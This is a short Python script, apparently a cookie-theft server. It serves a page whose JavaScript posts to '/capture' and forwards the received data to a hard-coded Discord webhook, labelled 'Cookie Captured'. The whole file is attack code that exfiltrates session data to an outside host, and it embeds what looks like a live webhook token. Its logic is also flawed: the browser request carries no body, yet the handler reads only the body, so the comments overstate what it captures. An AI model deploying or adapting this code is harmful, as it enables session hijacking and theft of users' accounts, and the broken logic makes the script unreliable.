import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Send the cookie to our OWN server (/capture)
    fetch('/capture', {
        method: 'POST',
        credentials: 'include',
        headers: {'Content-Type': 'application/json'}
    }).then(response => {
        console.log("Cookie sent to server");
    });
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # Read the cookie data sent from the browser
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Forward that data to Discord
        payload = {
            "content": f"**🍪 Cookie Captured:** `{post_data.decode()}`"
        }
        try:
            requests.post(WEBHOOK_URL, json=payload)
            print("Sent to Discord!")
        except Exception as e:
            print(f"Error sending to Discord: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
